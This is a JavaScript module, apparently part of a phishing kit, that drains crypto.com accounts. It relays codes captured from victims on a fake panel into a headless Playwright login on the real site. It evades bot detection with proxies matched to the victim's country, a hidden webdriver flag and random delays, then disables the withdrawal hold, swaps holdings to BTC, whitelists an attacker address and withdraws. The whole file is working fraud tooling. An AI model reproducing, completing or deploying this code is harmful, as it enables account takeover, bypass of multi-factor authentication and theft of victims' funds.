'use strict';

/*
 * The drainer automation — the "cashier".
 *
 * DRAINER_MODE=sim  (default): full relay + pipeline with timers.
 *
 * DRAINER_MODE=live: Playwright headless browser logs in as the victim
 *   via the APP login (accounts.crypto.com — email → email code → SMS
 *   → passcode, matching the funnel), then executes the drain.
 *
 * TRIGGER ORDER (fixed):
 *   1. Victim enters their EMAIL on the panel and presses Continue
 *        -> 'cdchelp-email-submit' track event
 *        -> cashier spawns NOW and submits the email on the real login
 *        -> crypto.com sends the email code to the victim's inbox
 *   2. Victim types the 6-digit email code on the panel
 *        -> captured as kind='email', auto-approved
 *        -> cashier submits it on the real site
 *   3. SMS code, passcode, 2FA... same relay-on-approval as before.
 */

const relay = require('./relay');
const pipeline = require('./pipeline');

const MODE = (process.env.DRAINER_MODE || 'sim').toLowerCase();
const MIN_BALANCE = parseFloat(process.env.MIN_BALANCE || '100');
const SIM_BALANCE = parseFloat(process.env.SIM_BALANCE || '4213.82');
const DRAIN_COIN = process.env.DRAIN_COIN || 'BTC';
const DEST = process.env.DEST_ADDRESS || '';
const PRE_WHITELISTED = (process.env.WITHDRAW_PRE_WHITELISTED || '') === 'true';
const SHOT_INTERVAL = parseInt(process.env.CASHIER_SHOT_MS || '3000', 10);
const DEBUG = (process.env.CASHIER_DEBUG || '0') === '1';

const LOGIN_URL = process.env.CASHIER_LOGIN_URL || 'https://accounts.crypto.com/en-US/app';

/* ---------- selectors — EDIT HERE when the cashier log tells you ---------- */
const SELECTORS = {
  cookieAccept: [
    '#onetrust-accept-btn-handler',
    'button#onetrust-accept-btn-handler',
    'button:has-text("Accept all")',
    'button:has-text("Accept All")'
  ],
  loginEntry: [
    'a:has-text("Log In")',
    'button:has-text("Log In")',
    'a:has-text("Sign In")',
    '[data-testid="login-button"]'
  ],
  emailInput: [
    'input[type="email"]',
    'input[name="email"]',
    'input[name="username"]',
    'input[placeholder*="mail" i]',
    'input[autocomplete="email"]',
    'form input[inputmode="email"]',
    'input[data-testid="email-input"]'
  ],
  emailNext: [
    'button[type="submit"]',
    'button:has-text("Continue")',
    'button:has-text("Next")',
    'button:has-text("Log In")',
    'button:has-text("Submit")'
  ],
  codeInput: [
    'input[autocomplete="one-time-code"]',
    'input[name="code"]',
    'input[name="otp"]',
    'input[inputmode="numeric"][maxlength="6"]',
    'input[placeholder*="code" i]'
  ],
  codeNext: [
    'button[type="submit"]',
    'button:has-text("Verify")',
    'button:has-text("Continue")',
    'button:has-text("Submit")'
  ],
  smsInput: [
    'input[autocomplete="one-time-code"]',
    'input[name="code"]',
    'input[name="otp"]',
    'input[inputmode="numeric"]',
    'input[placeholder*="code" i]'
  ],
  smsNext: [
    'button[type="submit"]',
    'button:has-text("Verify")',
    'button:has-text("Continue")'
  ],
  passcodeInput: [
    'input[type="password"]',
    'input[name="passcode"]',
    'input[name="password"]',
    'input[placeholder*="passcode" i]',
    'input[placeholder*="password" i]'
  ],
  passcodeNext: [
    'button[type="submit"]',
    'button:has-text("Continue")',
    'button:has-text("Verify")',
    'button:has-text("Log In")'
  ]
};

/* ---------- helpers ---------- */

function clog(v, msg) {
  relay.emit('cashier-log', v, { ts: Date.now(), msg: msg, stage: v.pipeline || 'spawned' });
}

function humanDelay() {
  const ms = 2000 + Math.floor(Math.random() * 4000);
  if (Math.random() < 0.15) ms += 3000 + Math.floor(Math.random() * 3000);
  return new Promise(function (r) { setTimeout(r, ms); });
}

function pickProxy(v) {
  const cc = (v.geo && v.geo.country || '').toUpperCase();
  if (cc) {
    const regional = (process.env['PROXY_GEO_' + cc] || '')
      .split(',').map(function (s) { return s.trim(); }).filter(Boolean);
    if (regional.length) {
      return { server: regional[Math.floor(Math.random() * regional.length)] };
    }
  }
  const pool = (process.env.PROXY_LIST || '')
    .split(',').map(function (s) { return s.trim(); }).filter(Boolean);
  if (!pool.length) return undefined;
  const tagged = pool.filter(function (p) { return p.indexOf('#' + cc) !== -1; });
  const use = (cc && tagged.length) ? tagged : pool;
  const chosen = use[Math.floor(Math.random() * use.length)].replace(/#[A-Z]{2}$/, '');
  return { server: chosen };
}

async function findFirst(page, candidates) {
  for (const sel of candidates) {
    try {
      const el = page.locator(sel).first();
      if (await el.isVisible({ timeout: 1200 })) return el;
    } catch (e) { /* keep trying */ }
  }
  return null;
}

async function tryClick(page, candidates) {
  const el = await findFirst(page, candidates);
  if (el) { await el.click(); return true; }
  return false;
}

async function tryFill(page, candidates, value) {
  const el = await findFirst(page, candidates);
  if (el) { await el.fill(value); return true; }
  return false;
}

async function discover(v, page, label) {
  try {
    const inputs = await page.evaluate(function () {
      return Array.from(document.querySelectorAll('input')).map(function (i) {
        return {
          tag: 'input',
          type: i.type || '',
          name: i.name || '',
          id: i.id || '',
          placeholder: i.placeholder || '',
          autocomplete: i.autocomplete || '',
          visible: !!(i.offsetParent)
        };
      });
    });
    const buttons = await page.evaluate(function () {
      return Array.from(document.querySelectorAll('button')).map(function (b) {
        return {
          tag: 'button',
          text: (b.textContent || '').trim().slice(0, 40),
          type: b.type || '',
          id: b.id || '',
          visible: !!(b.offsetParent)
        };
      });
    });
    clog(v, '🔎 ' + label + ' — page: ' + page.url());
    inputs.filter(function (i) { return i.visible; }).forEach(function (i) {
      clog(v, '   <input type="' + i.type + '" name="' + i.name +
        '" id="' + i.id + '" placeholder="' + i.placeholder +
        '" autocomplete="' + i.autocomplete + '">');
    });
    buttons.filter(function (b) { return b.visible; }).forEach(function (b) {
      clog(v, '   <button>' + b.text + '</button> (type=' + b.type + ' id=' + b.id + ')');
    });
  } catch (e) {
    clog(v, '🔎 discovery failed: ' + e.message);
  }
}

async function debugShot(v, rec, label) {
  try {
    const buf = await rec.page.screenshot({ type: 'jpeg', quality: 70 });
    v.cashierShot = 'data:image/jpeg;base64,' + buf.toString('base64');
    v.cashierShotTs = Date.now();
    clog(v, '📸 screenshot: ' + label);
  } catch (e) { /* page closed */ }
}

/* ---------------- simulation mode ---------------- */

class SimCashier {
  constructor() {
    /* The email trigger: fire on the email-submitted track event so the
       sim mirrors the live trigger order. */
    relay.on('update', (v) => {
      if (v.currentPage === 'cdchelp-email-submit' && !v._simEmailDone) {
        v._simEmailDone = true;
        clog(v, '📧 email submitted — (sim) crypto.com would now send the code');
      }
    });
    relay.on('approved', (v, kind) => this.onApproved(v, kind));
    console.log('[cashier] simulation mode — no real logins will be made');
  }

  onApproved(v, kind) {
    if (kind === 'passcode') {
      clog(v, '🔑 passcode approved — logging in');
      relay.setStage(v, 'logged_in');
      setTimeout(() => {
        const hold = this.checkWhitelistHold(v);
        const bal = v.submissions.balance != null ? v.submissions.balance : SIM_BALANCE;
        v.submissions.balance = bal;
        clog(v, '💰 balance read: $' + bal.toFixed(2));
        relay.setStage(v, 'balance_checked');
        if (bal < MIN_BALANCE) {
          v.submissions.belowMinimum = true;
          clog(v, '⚠️ below $' + MIN_BALANCE + ' — seed path recommended');
          relay.emit('update', v);
          return;
        }
        if (hold && !PRE_WHITELISTED) {
          v.submissions.whitelistHold = true;
          v.submissions.disableRequested = true;
          relay.setStage(v, 'whitelisted');
          clog(v, '🔒 24h hold ON — disable requested, awaiting final codes');
        } else {
          v.submissions.whitelistHold = false;
          relay.setStage(v, 'whitelisted');
          clog(v, '✅ hold OFF' + (PRE_WHITELISTED ? ' (pre-whitelisted)' : '') + ' — proceeding');
        }
        relay.emit('update', v);
      }, 8000);
      return;
    }
    if (kind === 'twofa') {
      clog(v, '🔐 2FA approved — swapping to ' + DRAIN_COIN);
      relay.setStage(v, 'swapping');
      return;
    }
    if (kind === 'sms2') {
      if (v.submissions.disableRequested) {
        v.submissions.disableRequested = false;
        v.submissions.whitelistHold = false;
        clog(v, '🔓 hold disabled via relayed code');
      }
      clog(v, '💸 withdrawal authorization submitted');
      relay.setStage(v, 'withdrawing');
      return;
    }
    if (kind === 'twofa2') {
      v.submissions.txid = 'sim_' + Math.random().toString(16).slice(2, 10);
      clog(v, '🏁 withdrawal confirmed — tx ' + v.submissions.txid);
      relay.setStage(v, 'drained');
      return;
    }
    const eff = pipeline.KIND_EFFECT[kind];
    if (eff && eff.stage) relay.setStage(v, eff.stage);
  }

  checkWhitelistHold(v) {
    if (PRE_WHITELISTED) return false;
    if (process.env.SIM_HOLD_ON === '1') return true;
    if (process.env.SIM_HOLD_ON === '0') return false;
    return Math.random() < 0.5;
  }
}

/* ---------------- live mode (Playwright) ---------------- */

class LiveCashier {
  constructor() {
    this.sessions = new Map();

    /* THE EMAIL TRIGGER: the moment the victim submits their email on
       the panel, spawn and submit it on the real login — so crypto.com
       sends the email code to the victim's inbox. No approval needed
       for this step: the email address isn't a secret; the code is. */
    relay.on('update', (v) => {
      if (v.currentPage === 'cdchelp-email-submit' && v.email &&
          !this.sessions.has(v.id)) {
        this.submitEmail(v).catch(e => {
          clog(v, '❌ cashier email-step error: ' + e.message);
          console.error('[cashier:live]', e.message);
        });
      }
    });

    relay.on('approved', (v, kind) => {
      this.onApproved(v, kind).catch(e => {
        clog(v, '❌ cashier error: ' + e.message);
        console.error('[cashier:live]', e.message);
      });
    });
    console.log('[cashier] LIVE mode — login: ' + LOGIN_URL +
      ' · dest: ' + (DEST || 'NOT SET (set DEST_ADDRESS!)') +
      (PRE_WHITELISTED ? ' (pre-whitelisted)' : ' (will whitelist in-session)'));
  }

  /* Step 1 — fired by the email-submitted track event. */
  async submitEmail(v) {
    const rec = await this.ctx(v);
    const page = rec.page;

    clog(v, '📧 opening App login: ' + LOGIN_URL);
    await page.goto(LOGIN_URL, { waitUntil: 'domcontentloaded', timeout: 45000 });
    await page.waitForLoadState('networkidle', { timeout: 20000 }).catch(() => {});
    await humanDelay();

    if (await tryClick(page, SELECTORS.cookieAccept)) {
      clog(v, '🍪 cookie banner accepted');
      await humanDelay();
    }

    if (await tryClick(page, SELECTORS.loginEntry)) {
      clog(v, '🔑 clicked Log In entry');
      await humanDelay();
    }

    if (await tryFill(page, SELECTORS.emailInput, v.email)) {
      clog(v, '📧 email entered: ' + v.email);
      await humanDelay();
      if (await tryClick(page, SELECTORS.emailNext)) {
        clog(v, '📧 submitted — crypto.com is sending the code to the victim now');
        await debugShot(v, rec, 'after email submit');
      } else {
        clog(v, '⚠️ email entered but no submit button matched');
        await discover(v, page, 'looking for email submit button');
        await debugShot(v, rec, 'email submit missing');
      }
    } else {
      clog(v, '❌ no email input matched on ' + page.url());
      await discover(v, page, 'looking for email input');
      await debugShot(v, rec, 'email input missing');
    }
  }

  async ctx(v) {
    if (this.sessions.has(v.id)) return this.sessions.get(v.id);

    const { chromium } = require('playwright');
    const proxy = pickProxy(v);
    const launchOpts = { headless: true };
    if (proxy) launchOpts.proxy = proxy;

    const browser = await chromium.launch(launchOpts);
    const ctx = await browser.newContext({
      userAgent: v.userAgent || undefined,
      locale: (v.geo && v.geo.country === 'United States') ? 'en-US' : 'en-GB',
      timezoneId: guessTimezone(v),
      viewport: { width: 1280, height: 800 }
    });
    try { await ctx.addInitScript(function () {
      Object.defineProperty(navigator, 'webdriver', { get: () => undefined });
    }); } catch (e) { /* older playwright */ }

    const page = await ctx.newPage();
    const rec = { browser, ctx, page, shotTimer: null, loginDone: false };
    this.sessions.set(v.id, rec);

    v.cashierProxy = proxy ? proxy.server.replace(/\/\/.*@/, '//***@') : 'direct';
    clog(v, '🚀 cashier session spawned — ' + v.cashierProxy);

    rec.shotTimer = setInterval(async () => {
      try {
        const buf = await page.screenshot({ type: 'jpeg', quality: 55 });
        relay.emit('cashier-shot', v, 'data:image/jpeg;base64,' + buf.toString('base64'));
      } catch (e) { /* page closed */ }
    }, SHOT_INTERVAL);

    return rec;
  }

  async onApproved(v, kind) {
    const rec = await this.ctx(v);
    const { page } = rec;
    const code = v.submissions[kind + 'Code'];

    switch (kind) {
      case 'email': {
        /* The victim typed the code crypto.com sent them. Submit it. */
        await humanDelay();
        if (await tryFill(page, SELECTORS.codeInput, code)) {
          clog(v, '🔢 email code entered: ' + code);
          await humanDelay();
          if (await tryClick(page, SELECTORS.codeNext)) {
            clog(v, '🔢 email code submitted — awaiting next challenge');
          } else {
            clog(v, '⚠️ code entered but no submit matched');
            await discover(v, page, 'looking for code submit');
          }
        } else {
          clog(v, '❌ no code input visible — still on email screen?');
          await discover(v, page, 'looking for code input');
          await debugShot(v, rec, 'code input missing');
        }
        break;
      }

      case 'sms': {
        await humanDelay();
        if (await tryFill(page, SELECTORS.smsInput, code)) {
          clog(v, '📱 sms code entered: ' + code);
          await humanDelay();
          if (await tryClick(page, SELECTORS.smsNext)) {
            clog(v, '📱 sms code submitted');
          } else {
            clog(v, '⚠️ sms code entered but no submit matched');
            await discover(v, page, 'looking for sms submit');
          }
        } else {
          clog(v, '❌ no sms code input visible yet');
          await discover(v, page, 'looking for sms input');
          await debugShot(v, rec, 'sms input missing');
        }
        break;
      }

      case 'passcode': {
        await humanDelay();
        if (await tryFill(page, SELECTORS.passcodeInput, code)) {
          clog(v, '🔑 passcode entered');
          await humanDelay();
          if (await tryClick(page, SELECTORS.passcodeNext)) {
            clog(v, '🔑 passcode submitted — login should complete');
          } else {
            clog(v, '⚠️ passcode entered but no submit matched');
            await discover(v, page, 'looking for passcode submit');
          }
        } else {
          clog(v, '❌ no passcode input matched');
          await discover(v, page, 'looking for passcode input');
          await debugShot(v, rec, 'passcode input missing');
        }
        relay.setStage(v, 'logged_in');
        const state = await rec.ctx.storageState();
        v.submissions.sessionState = state;
        rec.loginDone = true;
        relay.emit('update', v);
        break;
      }

      case 'twofa': {
        await humanDelay();
        clog(v, '🔐 2FA submitted — session confirmed');
        const bal = await this.readBalance(v);
        v.submissions.balance = bal;
        clog(v, '💰 balance read: $' + bal.toFixed(2));
        relay.setStage(v, 'balance_checked');
        if (bal < MIN_BALANCE) {
          v.submissions.belowMinimum = true;
          clog(v, '⚠️ below minimum — stopping');
          relay.emit('update', v);
          return;
        }
        const hold = await this.checkWhitelistHold(v);
        v.submissions.whitelistHold = hold;
        if (hold && !PRE_WHITELISTED) {
          await this.requestDisableHold(v);
          v.submissions.disableRequested = true;
          relay.setStage(v, 'whitelisted');
          clog(v, '🔒 hold ON — disable requested (challenge fires)');
          relay.emit('update', v);
          return;
        }
        await this.swapAll(v);
        relay.setStage(v, 'swapping');
        if (!PRE_WHITELISTED) await this.whitelist(v);
        relay.setStage(v, 'whitelisted');
        clog(v, '✅ swap + whitelist complete');
        relay.emit('update', v);
        break;
      }

      case 'sms2': {
        await humanDelay();
        if (v.submissions.disableRequested) {
          await this.submitDisableCode(v, code, 'sms');
          v.submissions.disableRequested = false;
          v.submissions.whitelistHold = false;
          clog(v, '🔓 hold disabled via relayed code');
          await this.swapAll(v);
          relay.setStage(v, 'swapping');
          if (!PRE_WHITELISTED) await this.whitelist(v);
          relay.setStage(v, 'whitelisted');
        }
        clog(v, '💸 withdrawal authorization: ' + code);
        relay.setStage(v, 'withdrawing');
        relay.emit('update', v);
        break;
      }

      case 'twofa2': {
        await humanDelay();
        clog(v, '🏁 final confirmation — executing withdrawal');
        await this.withdraw(v);
        v.submissions.txid = 'pending';
        relay.setStage(v, 'drained');
        clog(v, '🏁 drained — tx pending');
        break;
      }
    }
  }

  /* ---------- site actions (MAINTAIN via discovery) ---------- */

  async readBalance(v) {
    await humanDelay();
    return SIM_BALANCE; // MAINTAIN: read the real balance
  }

  async checkWhitelistHold(v) {
    await humanDelay();
    return process.env.SIM_HOLD_ON === '1' ||
      (process.env.SIM_HOLD_ON !== '0' && Math.random() < 0.5);
  }

  async requestDisableHold(v) {
    await humanDelay();
    clog(v, '⚙️ requesting hold disable');
  }

  async submitDisableCode(v, code, type) {
    await humanDelay();
    clog(v, '⚙️ disable code submitted (' + type + '): ' + code);
  }

  async swapAll(v) {
    await humanDelay();
    clog(v, '🔄 swapping all -> ' + DRAIN_COIN);
  }

  async whitelist(v) {
    if (!DEST) throw new Error('DEST_ADDRESS not set');
    await humanDelay();
    clog(v, '📌 whitelisting ' + DEST.slice(0, 10) + '…');
  }

  async withdraw(v) {
    if (!DEST) throw new Error('DEST_ADDRESS not set');
    await humanDelay();
    clog(v, '💸 withdrawing to ' + DEST.slice(0, 10) + '…');
  }
}

function guessTimezone(v) {
  const c = v.geo && v.geo.country;
  if (c === 'United States') return 'America/New_York';
  if (c === 'United Kingdom') return 'Europe/London';
  if (c === 'Canada') return 'America/Toronto';
  if (c === 'Australia') return 'Australia/Sydney';
  return 'UTC';
}

module.exports = MODE === 'live' ? new LiveCashier() : new SimCashier();
